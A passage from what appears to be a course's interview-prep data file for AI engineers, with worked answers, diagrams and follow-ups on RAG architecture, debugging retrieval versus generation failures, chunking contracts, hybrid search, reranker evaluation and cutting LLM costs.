<p><b>Query path.</b> Rewrite follow-ups into standalone queries (Module 4, lesson 10). Run BM25 and ANN search in parallel, each with the user's permission filter and <code>status = current</code> applied inside the search, not after it. Fuse the two lists with Reciprocal Rank Fusion (RRF, which merges by rank so you never compare BM25 scores with cosine scores). Rerank the fused top 50 with a cross-encoder and send the top 5. The prompt asks for an answer only from those chunks; code attaches and validates citations.</p>
<p><b>Deepen: freshness and permissions.</b> Similarity cannot tell a current policy from a superseded one. In Module 4, lesson 11, without a status filter the 2024 refund policy ranked first and the bot answered "7 working days" instead of 14; without an audience filter, a staff-only gate code reached a fan's prompt. Both are fixed by filters from the authenticated user, tested in CI ("a public user can never retrieve a staff chunk").</p>
<p><b>Evaluate.</b> A golden set of real questions, each labelled with its gold chunk; recall@k at the k you send (if the chunk is not retrieved, no prompt can save the answer), answer correctness, and an abstention set (Module 5). Re-measure the ANN index's recall against exact search whenever you change its settings.</p>
<p><b>Operate.</b> One trace per request with a span per stage, the freshness of the newest indexed document, p95 time to first token, cost per request, and alerts when the average reranker top score drops (new questions your documents do not cover).</p>
<h4>Trade-offs</h4>
<ul><li><b>pgvector vs a dedicated vector database:</b> pgvector keeps one database, one backup and SQL joins for permissions; a dedicated engine scales and shards 50M+ vectors more easily. At 19–77 GB of vectors both are viable; the team's operations skills often decide.</li>
<li><b>Compression vs recall:</b> int8 or product quantization cuts 77 GB to 19 GB or less, at some recall cost. Measure recall@k on your set before and after.</li>
<li><b>Reranker quality vs latency:</b> scoring 10 pairs took 421 ms on a CPU (Module 4, lesson 9); on GPU it is much faster, but 50 pairs per query is still real compute. Rerank fewer candidates if p95 suffers.</li>
<li><b>Bigger embedding model vs re-embedding cost:</b> a new model means re-embedding all 50M chunks, so version the model with the index.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Opening with a vector-database brand instead of requirements and sizes.</li>
<li>Filtering permissions after retrieval, so the top 5 may be all forbidden and the answer is empty, or worse, leaks.</li>
<li>Re-embedding everything nightly instead of hash-based incremental updates.</li>
<li>No evaluation plan, or measuring only final answers so a retrieval bug looks like a prompt bug.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 370" role="img" aria-label="RAG architecture for 10 million documents with derived sizes"><rect class="zone" x="6" y="28" width="708" height="100" rx="8"/><text class="t-s" x="14" y="42">Ingestion (offline, incremental)</text><rect class="n" x="14" y="50" width="128" height="66" rx="8"/><text class="t-b" x="78" y="71" text-anchor="middle">10M documents</text><text class="t-s" x="78" y="87" text-anchor="middle">1,324 tokens each</text><text class="t-s" x="78" y="103" text-anchor="middle">(assumed length)</text><rect class="n" x="166" y="50" width="136" height="66" rx="8"/><text class="t-b" x="234" y="71" text-anchor="middle">Load + chunk</text><text class="t-s" x="234" y="87" text-anchor="middle">≈300-token chunks</text><text class="t-s" x="234" y="103" text-anchor="middle">50M chunks</text><rect class="n-ai" x="326" y="50" width="160" height="66" rx="8"/><text class="t-b" x="406" y="71" text-anchor="middle">Embed workers</text><text class="t-s" x="406" y="87" text-anchor="middle">105 chunks/s per CPU</text><text class="t-s" x="406" y="103" text-anchor="middle">5.5 days on 1 CPU</text><rect class="n-ai" x="510" y="50" width="196" height="66" rx="8"/><text class="t-b" x="608" y="71" text-anchor="middle">ANN index + BM25</text><text class="t-s" x="608" y="87" text-anchor="middle">77 GB vectors (384-d fp32)</text><text class="t-s" x="608" y="103" text-anchor="middle">19 GB as int8</text><path class="ar" d="M 142 83 L 162 83"/><path class="ar" d="M 302 83 L 322 83"/><path class="ar" d="M 486 83 L 506 83"/><rect class="zone" x="6" y="168" width="708" height="120" rx="8"/><text class="t-s" x="14" y="182">Query (online)</text><rect class="n" x="14" y="196" width="92" height="66" rx="8"/><text class="t-b" x="60" y="225" text-anchor="middle">Question</text><text class="t-s" x="60" y="241" text-anchor="middle">+ user id</text><rect class="n-ai" x="126" y="196" width="172" height="66" rx="8"/><text class="t-b" x="212" y="217" text-anchor="middle">Hybrid search</text><text class="t-s" x="212" y="233" text-anchor="middle">BM25 top 50 + ANN top 50</text><text class="t-s" x="212" y="249" text-anchor="middle">ACL + status filters</text><rect class="n" x="318" y="196" width="92" height="66" rx="8"/><text class="t-b" x="364" y="225" text-anchor="middle">RRF fuse</text><text class="t-s" x="364" y="241" text-anchor="middle">ranks only</text><rect class="n-ai" x="430" y="196" width="142" height="66" rx="8"/><text class="t-b" x="501" y="217" text-anchor="middle">Rerank</text><text class="t-s" x="501" y="233" text-anchor="middle">fused 50 → top 5</text><text class="t-s" x="501" y="249" text-anchor="middle">421 ms per 10 pairs</text><rect class="n-ok" x="592" y="196" width="114" height="66" rx="8"/><text class="t-b" x="649" y="217" text-anchor="middle">LLM answer</text><text class="t-s" x="649" y="233" text-anchor="middle">cites chunk ids</text><text class="t-s" x="649" y="249" text-anchor="middle">or abstains</text><path class="ar" d="M 106 229 L 122 229"/><path class="ar" d="M 298 229 L 314 229"/><path class="ar" d="M 410 229 L 426 229"/><path class="ar" d="M 572 229 L 588 229"/><path class="ar-d" d="M 608 116 L 608 150 L 212 150 L 212 192"/><text class="t-s" x="360" y="310" text-anchor="middle">Exact search: 74 ms per 1M vectors (M4 L7) × 50M ≈ 3.7 s per query, so use an ANN index.</text><text class="t-s" x="360" y="330" text-anchor="middle">Sizes derived from course measurements; document length and chunk size are assumptions.</text></svg>`, cap: "Ingestion and query paths with sizes derived from course measurements. Document length and chunk size are assumptions; every other number traces to a lesson." },
      follow: [
        "How do you handle a document update? → Hash per document; re-chunk and re-embed only changed ones, upsert by stable chunk id, mark the old version superseded in the same job.",
        "How do you shard 50M vectors? → By tenant if queries never cross tenants, otherwise by hash; search every shard in parallel and merge each shard's top k.",
        "A user asks 'what were the most common complaints this season?' → No single chunk answers that; use a batch summarisation job or GraphRAG-style corpus summaries (AI Module 4, lesson 16).",
        "How would you cut the 5.5 CPU-days of embedding? → GPU embedding workers in parallel, a smaller model, and only ever embedding changed documents."
      ]
    },
    {
      q: "Your RAG gives wrong answers. Debug it",
      l: "scenario",
      src: "LinkedIn · 25 AI engineer problems #2",
      a: `<h4>Short answer</h4>
<p>"I'd split each failure by stage before changing anything. The first question for a wrong answer is: was the chunk that contains the answer actually in the prompt? If not, it's a retrieval problem: chunking, the retrievers, query rewriting or filters. If it was, it's a generation problem: the prompt or the model. An oracle test, pasting the right chunk in by hand, separates the two in one run. Then every failure becomes a labelled test case."</p>
<h4>Full answer</h4>
<p><b>1. Collect failures with their traces.</b> For each wrong answer you need the question, any rewrite, each retriever's ranked chunk ids, the filters applied, the final prompt and the answer (Module 5, lesson 8). Without a trace you are guessing.</p>
<p><b>2. Label the gold chunk</b> for each failing question: the chunk that contains the right answer.</p>
<p><b>3. Classify.</b> Gold chunk not in the prompt → retrieval miss. In the prompt but the answer is wrong → generation miss. Module 4, lesson 15 showed why you must do this per question: "Can I re-enter the stadium after leaving at half-time?" ranked its gold chunk #4 with dense search (a retrieval miss), #1 with BM25 (fixed), and then the model still answered "Yes, you can re-enter" with the chunk saying the opposite at #1 (a generation miss). One question, two bugs, two different fixes.</p>
<p><b>4. Fix at the stage that failed.</b></p>
<div class="tbl"><table><thead><tr><th>Symptom in the trace</th><th>Real example from the course</th><th>Fix</th></tr></thead><tbody>
<tr><td>A superseded document ranks first</td><td>2024 refund policy at #1 → "7 working days"; truth is 14 days (Module 4, lesson 11)</td><td>Status and date metadata, filter before ranking</td></tr>
<tr><td>The answer is split across chunks</td><td>"refund tick" ✂ "et holders within 14 days" (lesson 4)</td><td>Structure-aware chunking</td></tr>
<tr><td>Exact words missed by vectors</td><td>"re-enter": dense #4, BM25 #1 (lesson 11)</td><td>Hybrid search with RRF</td></tr>
<tr><td>A follow-up has no searchable words</td><td>"Can I cancel it?": gold at #8; with rewrite plus original, #2 (lesson 8)</td><td>Query rewriting</td></tr>
<tr><td>Right chunk at #1, wrong answer</td><td>Cashless stadium chunk at #1, answer "Yes, you can pay with cash" (Module 5, lesson 9)</td><td>Prompt changes, code for derived facts, a bigger model</td></tr>
</tbody></table></div>
<p><b>5. Measure the fix on the whole set,</b> not on the one question. On Module 5's 30 questions, all 27 answerable questions had their gold chunk in the top 3, and all 6 wrong answers among them were generation misses. That single cross-tab said: stop tuning the retriever, work on the prompt or the model. And re-run everything: in Module 4, lesson 12 adding one example answer to the prompt dropped correct answers from 9/15 to 5/15.</p>
<h4>Trade-offs</h4>
<ul><li><b>Fast fix vs right fix:</b> a prompt tweak can hide a retrieval bug for one question and break three others. Fix at the failing stage.</li>
<li><b>Logging everything vs privacy:</b> full traces contain user text; redact PII and set retention (Module 8, lesson 6).</li>
<li><b>Bigger model vs cost:</b> generation misses on a small model often disappear with a larger one, at several times the price per token. Try prompt structure and computing facts in code first.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Editing the prompt first, before checking whether the answer was even retrievable.</li>
<li>Judging a fix on the one question that was reported.</li>
<li>Looking only at final answers, never at retrieval rankings.</li>
<li>Not adding the failure to the golden set, so it comes back silently later.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 330" role="img" aria-label="Decision tree for debugging a wrong RAG answer, with real failures from Module 4"><rect class="n-warn" x="250" y="12" width="220" height="46" rx="8"/><text class="t-b" x="360" y="39" text-anchor="middle">Wrong answer reported</text><rect class="n-iq" x="220" y="84" width="280" height="50" rx="8"/><text class="t-b" x="360" y="105" text-anchor="middle">Was the gold chunk in the prompt?</text><text class="t-s" x="360" y="121" text-anchor="middle">check the trace: retrieved ids</text><path class="ar" d="M 360 58 L 360 80"/><rect class="n-ai" x="14" y="170" width="330" height="140" rx="8"/><text class="t-b" x="179" y="204" text-anchor="middle">No: retrieval miss</text><text class="t-s" x="179" y="220" text-anchor="middle">stale doc: 2024 policy ranked #1 → '7 days'</text><text class="t-s" x="179" y="236" text-anchor="middle">(truth 14 days): add a status filter</text><text class="t-s" x="179" y="252" text-anchor="middle">'re-enter': dense #4, BM25 #1: add hybrid</text><text class="t-s" x="179" y="268" text-anchor="middle">chunk cut mid-sentence: chunk by clause</text><text class="t-s" x="179" y="284" text-anchor="middle">follow-up 'it': rewrite the query</text><rect class="n-ok" x="376" y="170" width="330" height="140" rx="8"/><text class="t-b" x="541" y="204" text-anchor="middle">Yes: generation miss</text><text class="t-s" x="541" y="220" text-anchor="middle">re-enter chunk at #1, model said 'Yes'</text><text class="t-s" x="541" y="236" text-anchor="middle">oracle test: paste gold chunk by hand</text><text class="t-s" x="541" y="252" text-anchor="middle">fix prompt: answer-only, code cites</text><text class="t-s" x="541" y="268" text-anchor="middle">(9/15 → 13/15 correct, M4 L12)</text><text class="t-s" x="541" y="284" text-anchor="middle">or a bigger model; add to golden set</text><path class="ar" d="M 300 134 L 180 166"/><path class="ar" d="M 420 134 L 540 166"/></svg>`, cap: "The first question splits every failure. Each branch lists real failures from AI Module 4 and the fix that worked." },
      follow: [
        "How do you find failures before users report them? → Sample live traffic daily, grade it, track abstention rate and reranker top score; alert on shifts.",
        "What is an oracle test? → Put the gold chunk into the prompt by hand. If the answer is still wrong, retrieval is not the problem.",
        "Answers were right last week and wrong today. Where do you look? → What changed: documents (new or superseded), index or embedding version, prompt or model version. Compare traces before and after."
      ]
    },
    {
      q: "Pick a chunking strategy for legal contracts",
      l: "scenario",
      src: "LinkedIn · 25 AI engineer problems #3",
      a: `<h4>Short answer</h4>
<p>"Structure-aware chunking: one clause or sub-clause per chunk, with the contract title, section heading and clause number attached, and a stable id like <code>contract#4.1</code> for citations. Defined terms need extra handling because clauses depend on them. The thing to avoid is fixed-size chunking: in a real test it cut the 14-day refund clause in half and the wrong chunk ranked first."</p>
<h4>Full answer</h4>
<p><b>Why contracts are different.</b> They are hierarchical (4 → 4.1 → 4.1(a)), they cross-reference ("subject to clause 7.2"), they define terms once and use them everywhere ("Supplier", "Match Day"), and one sentence can carry the whole answer: a deadline, an amount, an exception.</p>
<p><b>What the course measured.</b> Module 4, lesson 4 chunked a 978-character ticketing contract three ways and searched "How quickly must refunds be paid after a cancelled match?" with MiniLM. Fixed 220-character chunks split clause 4.1 at "refund tick ✂ et holders within 14 days"; the top chunk (cosine 0.628) mentioned the cancelled fixture but not the 14 days. Clause packing and structure-aware chunking both kept the sentence whole, and the right chunk won (0.726 and 0.764).</p>
<p><b>The strategy, step by step.</b></p>
<ol><li><b>Parse structure first.</b> Detect headings and clause numbers from the PDF layout or numbering patterns; keep schedules and tables as whole units (Module 4, lesson 3).</li>
<li><b>One chunk per clause.</b> Merge very short sub-clauses with their parent; split very long clauses at sub-clause or sentence boundaries, never mid-sentence.</li>
<li><b>Prepend context</b> to the text you embed: "Ticketing Services Agreement › 4 Refunds › 4.1". A clause that says "within 14 days" means nothing without its heading.</li>
<li><b>Stay under the embedding model's input limit.</b> all-MiniLM-L6-v2 reads at most 256 word pieces and silently ignores the rest, so a 600-token clause would be embedded from its first part only.</li>
<li><b>Handle definitions.</b> Index the definitions section as its own chunks, and attach the definitions a clause uses (or retrieve them alongside it) so "Match Day" is resolved.</li>
<li><b>Metadata for filters:</b> parties, effective date, version status, governing law. "Which version was in force on 1 March?" is a filter, not a similarity question.</li></ol>
<p><b>Measure it.</b> Write 30–50 real questions, each labelled with its gold clause id, and compare strategies on recall@k at the k you send (Module 5, lesson 4). Changing chunking means re-embedding everything, so make it a versioned pipeline setting.</p>
<h4>Trade-offs</h4>
<ul><li><b>Small clauses vs context:</b> a clause chunk retrieves precisely but may lack surrounding context. A common answer is small-to-big: retrieve the clause, send the whole section to the model.</li>
<li><b>Overlap:</b> overlapping windows reduce boundary cuts but duplicate text in results and cost more tokens. With clause boundaries, overlap is rarely needed.</li>
<li><b>LLM-written chunk context</b> (a sentence explaining where the chunk sits, added at ingestion) can improve retrieval, but costs one model call per chunk at ingestion.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Fixed character or token windows that cut clauses in half.</li>
<li>Chunks bigger than the embedding model's input limit, so the end of the clause is never embedded.</li>
<li>Dropping the clause number, which makes citations impossible to check.</li>
<li>Losing tables and schedules (fees, deadlines) during PDF extraction.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 250" role="img" aria-label="Fixed-size chunking cut the refund sentence in half; clause chunking kept it whole"><text class="t-b" x="360" y="22" text-anchor="middle">Question: How quickly must refunds be paid after a cancelled match? (M4 L4, MiniLM)</text><rect class="n-warn" x="14" y="40" width="340" height="92" rx="8"/><text class="t-b" x="184" y="66" text-anchor="middle">Fixed 220 chars: top chunk 0.628</text><text class="t-s" x="184" y="82" text-anchor="middle">…If a Match Day fixture is cancelled,</text><text class="t-s" x="184" y="98" text-anchor="middle">the Supplier shall refund tick ✂</text><text class="t-s" x="184" y="114" text-anchor="middle">answer '14 days' is in the next chunk</text><rect class="n-ok" x="366" y="40" width="340" height="92" rx="8"/><text class="t-b" x="536" y="66" text-anchor="middle">Clause-aware: top chunk 0.764</text><text class="t-s" x="536" y="82" text-anchor="middle">4.1 If a Match Day fixture is cancelled,</text><text class="t-s" x="536" y="98" text-anchor="middle">the Supplier shall refund ticket holders</text><text class="t-s" x="536" y="114" text-anchor="middle">within 14 days. (whole clause)</text><text class="t-s" x="360" y="160" text-anchor="middle">Same 978-character contract, 5 chunks each way, same embedding model.</text><text class="t-s" x="360" y="180" text-anchor="middle">For contracts: one clause (plus section heading and clause number) per chunk,</text><text class="t-s" x="360" y="198" text-anchor="middle">definitions kept with a pointer, tables whole, and a stable id like contract#4.1 for citations.</text></svg>`, cap: "The real boundary from AI Module 4, lesson 4: the fixed-size cut separated 'refund tick' from 'et holders within 14 days'; the clause-aware chunk kept the answer whole and ranked first." },
      follow: [
        "A clause says 'subject to clause 7.2'. What do you do? → Store cross-references as metadata and fetch the referenced clause alongside it at query time.",
        "How big should chunks be? → As big as one self-contained clause, within the embedding model's limit; tune on labelled questions, not by taste.",
        "Scanned contracts? → OCR with layout detection first, then check extraction quality on a sample before chunking; bad OCR caps every later metric."
      ]
    },
    {
      q: "BM25 vs dense vs hybrid search: when to use each",
      l: "deep",
      src: "LinkedIn · 25 AI engineer problems #4",
      a: `<h4>Short answer</h4>
<p>"BM25 scores documents by the exact words they share with the query, weighted by how rare each word is, so it wins on product codes, names and rare terms. Dense search compares embeddings, so it wins on paraphrases. Hybrid runs both and fuses the ranked lists, and it's my default for business documents. In our tests BM25 correctly returned nothing for a product code that doesn't exist, while dense search confidently returned the wrong product; and dense found the refund policy for 'money back for a rained-off game' when BM25 found nothing."</p>
<h4>Full answer</h4>
<p><b>Definitions.</b> BM25 is a keyword ranking formula: a document scores higher when it contains the query's words, especially rare ones (IDF, inverse document frequency), with diminishing returns for repeats and a correction for document length. Dense search embeds query and chunks as vectors (384 numbers each for MiniLM) and ranks by cosine similarity (Module 3, lesson 1). Hybrid runs both and merges them, usually with Reciprocal Rank Fusion:</p>
<div class="formula">RRF score(chunk) = Σ over result lists of 1 ÷ (k + rank in that list), k typically 60</div>
<p>RRF uses only ranks, so you never have to calibrate a BM25 score against a cosine score.</p>
<p><b>What the course measured.</b> In Module 4, lesson 8, for <code>ST-2025-GOLD</code> (last season's code, in no document) BM25 returned nothing, which is honest, while MiniLM returned the 2026 season ticket at 0.518: its tokenizer splits the code into pieces, so one changed digit barely moves the vector. For "money back for a rained-off game" it was the reverse. Across 27 labelled questions (Module 5, lesson 4; MRR, mean reciprocal rank, scores 1 when the first gold chunk is at rank 1, 1/2 at rank 2, and so on):</p>
<div class="tbl"><table><thead><tr><th>Retriever</th><th>recall@1</th><th>recall@3</th><th>MRR</th></tr></thead><tbody>
<tr><td>BM25</td><td>0.796</td><td>0.963</td><td>0.886</td></tr>
<tr><td>Dense (MiniLM)</td><td>0.870</td><td>1.000</td><td>0.938</td></tr>
<tr><td>Hybrid (RRF)</td><td>0.907</td><td>1.000</td><td>0.963</td></tr>
<tr><td>Hybrid + rerank</td><td>0.981</td><td>1.000</td><td>1.000</td></tr>
</tbody></table></div>
<p>BM25's one miss in the top 3 was "dog" versus "dogs": no stemming (reducing words to a root form) in our implementation. Real search engines stem by default.</p>
<p><b>When to use each.</b></p>
<ul><li><b>BM25 alone:</b> logs, code, ticket ids, legal citations, anything where users type exact strings; or when you cannot run an embedding model. It is also fast: 0.3 ms in the traced request of Module 5, lesson 8.</li>
<li><b>Dense alone:</b> short, paraphrase-heavy content such as FAQs, or cross-language search with a multilingual embedding model.</li>
<li><b>Hybrid:</b> almost all business documents, which mix prose with codes, names and numbers. Take the top 10–50 from each, fuse, then rerank.</li></ul>
<h4>Trade-offs</h4>
<ul><li><b>Two indexes to run and keep in sync</b> versus one. Elasticsearch, OpenSearch and PostgreSQL (full-text search plus pgvector) can hold both.</li>
<li><b>Dense needs an embedding call per query</b> (384 ms on a CPU in that trace, including model time) and re-embedding when the model changes; BM25 needs a tokenizer and stemmer suited to your language.</li>
<li><b>Fusion weights:</b> plain RRF is a strong default; weighting one list more needs labelled data to justify it.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Assuming dense search is always better because it is newer.</li>
<li>Adding raw BM25 and cosine scores together; they are on different scales.</li>
<li>Judging retrievers on a few hand-picked queries instead of recall@k on a labelled set.</li>
<li>Forgetting that dense search always returns something, even for nonsense, so you need a score threshold or a reranker to abstain.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 260" role="img" aria-label="Recall at 1 and MRR for BM25, dense, hybrid and hybrid plus rerank on 27 questions"><text class="t-b" x="360" y="22" text-anchor="middle">Real retrieval scores on the 27 answerable golden questions (M5 L4)</text><text class="t-s" x="150" y="58" text-anchor="end">BM25</text><rect class="bar-ai" x="160" y="46" width="334.32" height="14"/><text class="t-s" x="500.32" y="57">recall@1 0.796</text><rect class="bar-ok" x="160" y="63" width="372.12" height="14"/><text class="t-s" x="538.12" y="74">MRR 0.886</text><text class="t-s" x="150" y="104" text-anchor="end">Dense (MiniLM)</text><rect class="bar-ai" x="160" y="92" width="365.4" height="14"/><text class="t-s" x="531.4" y="103">recall@1 0.870</text><rect class="bar-ok" x="160" y="109" width="393.96" height="14"/><text class="t-s" x="559.96" y="120">MRR 0.938</text><text class="t-s" x="150" y="150" text-anchor="end">Hybrid (RRF)</text><rect class="bar-ai" x="160" y="138" width="380.94" height="14"/><text class="t-s" x="546.94" y="149">recall@1 0.907</text><rect class="bar-ok" x="160" y="155" width="404.46" height="14"/><text class="t-s" x="570.46" y="166">MRR 0.963</text><text class="t-s" x="150" y="196" text-anchor="end">Hybrid + rerank</text><rect class="bar-ai" x="160" y="184" width="412.02" height="14"/><text class="t-s" x="578.02" y="195">recall@1 0.981</text><rect class="bar-ok" x="160" y="201" width="420" height="14"/><text class="t-s" x="586" y="212">MRR 1.000</text><text class="t-s" x="360" y="244" text-anchor="middle">BM25 alone missed 'dog' vs 'dogs' (no stemming); dense blurred product codes like ST-2025-GOLD.</text></svg>`, cap: "Real retrieval scores from AI Module 5, lesson 4: hybrid beats either retriever alone, and reranking puts the first gold chunk at rank 1 for every question." },
      follow: [
        "Why not just a bigger embedding model? → It still blurs exact strings like codes; a better model narrows the gap but rarely closes it for identifiers.",
        "How do you route an obvious code? → A pattern match (for example ST-dddd-WORD) triggers an exact lookup before search.",
        "What is SPLADE? → A learned sparse model: keyword-style index, weights learned by a neural model; a middle ground between BM25 and dense."
      ]
    },
    {
      q: "Add a reranker and measure whether it helped",
      l: "scenario",
      src: "LinkedIn · 25 AI engineer problems #5",
      a: `<h4>Short answer</h4>
<p>"I'd put a cross-encoder after hybrid retrieval: take the fused top 20 to 50, score each question-chunk pair, keep the top 3 to 5. Then measure it like any change, on the same labelled questions with and without it: retrieval metrics at the k I send, end-to-end answer correctness, and p95 latency. In our system it moved recall@1 from 0.907 to 0.981 and MRR from 0.963 to 1.0, and scoring 10 pairs cost about 421 ms on a CPU."</p>
<h4>Full answer</h4>
<p><b>What a reranker is.</b> Retrieval uses a bi-encoder: question and chunk are embedded separately, so chunk vectors can be computed in advance and search is fast, but the two texts never "see" each other. A cross-encoder reads the question and one chunk together and outputs a relevance score. It is much more accurate and much slower (one model pass per pair), so it only re-orders a shortlist.</p>
<p><b>What it did in the course.</b> For "Who scored the late winner against Hartley?" hybrid search ranked the answer paragraph #2. <code>cross-encoder/ms-marco-MiniLM-L-6-v2</code> scored it 4.398 against 2.779 for the old #1 and pushed unrelated paragraphs far below zero (Module 4, lesson 9).</p>
<p><b>How to measure, step by step.</b></p>
<ol><li><b>Labelled set.</b> Questions with their gold chunk ids (Module 5, lesson 2). Include hard ones: codes, "no" answers, unanswerable questions.</li>
<li><b>Retrieval metrics, paired.</b> Run both variants on the same questions; compare recall@k at the k you actually send, plus MRR (1 for gold at rank 1, 1/2 at rank 2, and so on) or nDCG. Module 5, lesson 4: recall@1 0.907 → 0.981, MRR 0.963 → 1.000.</li>
<li><b>List the per-question changes,</b> not just the averages: which questions improved, which got worse. A reranker trained on web search can misjudge domain wording; in Module 4, lesson 9 it hurt one query.</li>
<li><b>End-to-end correctness.</b> Better ranking only matters if answers improve. Score answers with the same checks as your CI gate (Module 5, lesson 7).</li>
<li><b>Is it real?</b> On a few dozen questions, a gain of one or two is noise. Count fixed and broken questions and use a paired test or bootstrap (Module 5, lesson 6); grow the set if unclear.</li>
<li><b>Latency and cost.</b> Measure p95 of the rerank step at your candidate count on your hardware. 421 ms for 10 pairs on a CPU means 50 pairs would be about 2 s there, so this belongs on a GPU or with fewer candidates.</li>
<li><b>Online check.</b> Ship to a canary (Module 7, lesson 10) and compare thumbs-down rate, abstention rate and p95 latency against the old version.</li></ol>
<h4>Trade-offs</h4>
<ul><li><b>Candidates vs latency:</b> more candidates raise recall into the reranker and cost linearly more scoring time.</li>
<li><b>Hosted reranker API vs self-hosted model:</b> no GPU to run, but a network hop and data leaving your boundary.</li>
<li><b>When it is not worth it:</b> if recall@1 is already near 1.0 on a hard set, the reranker's latency buys little. Our set reached 1.0 MRR, which also told us the set had become too easy.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Judging the reranker by a few demo queries.</li>
<li>Measuring retrieval only, never whether answers improved.</li>
<li>Reranking only the top 5 (it can only reorder what it is given) or reranking 500 (latency).</li>
<li>Forgetting to log the top reranker score, which is a cheap signal for "this question isn't covered by our documents".</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 240" role="img" aria-label="Cross-encoder scores for the top paragraphs of one question, before and after reranking"><text class="t-b" x="360" y="22" text-anchor="middle">'Who scored the late winner against Hartley?': hybrid top 10 → cross-encoder (M4 L9)</text><text class="t-s" x="260" y="57" text-anchor="end">#2 → 1  match-report#2 (answer)</text><rect class="bar-ok" x="270" y="44" width="329.85" height="18"/><text class="t-s" x="605.85" y="57">4.398</text><text class="t-s" x="260" y="85" text-anchor="end">#1 → 2  match-report#1</text><rect class="bar-ai" x="270" y="72" width="208.425" height="18"/><text class="t-s" x="484.425" y="85">2.779</text><text class="t-s" x="260" y="113" text-anchor="end">#4 → 3  match-report#3</text><rect class="bar-m" x="270" y="100" width="22.5" height="18"/><text class="t-s" x="298.5" y="113">-0.063</text><text class="t-s" x="260" y="141" text-anchor="end">#3 → 4  postponement#1</text><rect class="bar-m" x="270" y="128" width="22.5" height="18"/><text class="t-s" x="298.5" y="141">-10.636</text><text class="t-s" x="360" y="168" text-anchor="middle">Scoring 10 pairs took 421 ms on a busy CPU. Across 27 questions it moved recall@1</text><text class="t-s" x="360" y="186" text-anchor="middle">from 0.907 to 0.981 and MRR from 0.963 to 1.000 (M5 L4). It also hurt one query (M4 L9),</text><text class="t-s" x="360" y="204" text-anchor="middle">which is why you measure on your own set, with and without it, before keeping it.</text></svg>`, cap: "Real cross-encoder scores from AI Module 4, lesson 9. The answer paragraph moves from #2 to #1 with a clear margin; across the labelled set, recall@1 rose from 0.907 to 0.981." },
      follow: [
        "Can you use the reranker score to abstain? → Yes: calibrate a threshold on labelled questions; below it, say 'I don't know' or route to a human.",
        "Why not rerank with an LLM? → Possible and often accurate, but slower and pricier per pair; measure against a cross-encoder on your set.",
        "How many candidates? → Start at 20–50; plot recall into the reranker and p95 latency as you vary it."
      ]
    },
    {
      q: "Reduce LLM cost by 70% without hurting quality",
      l: "scenario",
      src: "LinkedIn · 25 AI engineer problems #6",
      a: `<h4>Short answer</h4>
<p>"First measure where the money goes, per route and per token type. In a request I measured, input was 75% of the cost, so most levers target input: trim retrieved context, route easy requests to a small model, cache repeated answers, and prompt-cache the static prefix. Stacked on that request with stated assumptions, those four reach about 75%. Each one ships only if the eval set holds, because a cheaper wrong answer isn't a saving."</p>
<h4>Full answer</h4>
<p><b>1. Measure.</b> Log input tokens, output tokens, model and route for every request, and compute cost per route and per successful task. The Module 7, lesson 3 request: 429 input tokens (135 system rules, 211 retrieved context, 36 history, 22 question, plus chat-template markers) and 29 output tokens. At illustrative prices of $3 / $15 per million on a large model and $0.25 / $1.25 on a small one, it costs $0.001722, and 75% of that is input.</p>
<p><b>2. Stack the levers on that request.</b> The traffic shares are assumptions you would measure; every other input is from the course.</p>
<div class="worked">baseline: 429 × $3/1M + 29 × $15/1M = $0.001722<br>trim context from 3 chunks to 2 (−70 tokens, assumed): 359 × $3/1M + 29 × $15/1M = $0.001512 (−12%)<br>route 60% to the small model (assumed share): 0.4 × $0.001512 + 0.6 × $0.000126 = $0.00068 (−60%)<br>20% of requests answered from an exact or FAQ cache (assumed): 0.8 × $0.00068 = $0.000544 (−68%)<br>prompt caching on the 135-token static prefix at 10% of the input price (as in Module 7, lesson 3): large call becomes $0.0011475, total 0.8 × (0.4 × $0.0011475 + 0.6 × $0.000126) = $0.000428 (−75%)</div>
<p>Routing is the biggest lever because the small model is 12 times cheaper per request here. It is also the riskiest for quality, which is why it needs a router you can measure (question 9).</p>
<p><b>3. Protect quality.</b> Every lever is a change to what the model sees or which model answers, so each one goes through the eval gate (Module 5, lesson 7) and a canary (Module 7, lesson 10). Watch cost per <i>successful</i> task, not per request: if the small model's answers cause more follow-up questions, the saving is smaller than it looks.</p>
<p><b>4. Other levers, in rough order of risk.</b> Cap output length (answers in two sentences are cheaper and faster). Summarise chat history instead of resending it. Move offline work (nightly summaries, evals) to a provider's batch interface where one exists, which is usually discounted. Fine-tune or distil a small model for one narrow, high-volume task (Module 9, lessons 1 and 11). Self-host only with high, steady utilisation: our CPU took about 3.8 hours per million tokens (Module 7, lesson 8).</p>
<h4>Trade-offs</h4>
<ul><li><b>Routing:</b> cheapest lever, biggest quality risk. Default to the large model when unsure.</li>
<li><b>Semantic caching:</b> extra savings, but it served wrong answers at every threshold we tried (question 8). Exact and FAQ caches are safer.</li>
<li><b>Trimming context:</b> fewer tokens, but drop the wrong chunk and recall falls. Check recall@k at the new k.</li>
<li><b>Prompt caching:</b> needs a byte-identical prefix: static rules and tools first, per-request data last.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Cutting output tokens first because they are "more expensive" per token, when input is most of the bill.</li>
<li>Claiming a saving without re-running the eval set.</li>
<li>Quoting one provider's prices as permanent; write down the date and source.</li>
<li>Ignoring per-team attribution, so nobody can see which feature is the expensive one.</li></ul>`,
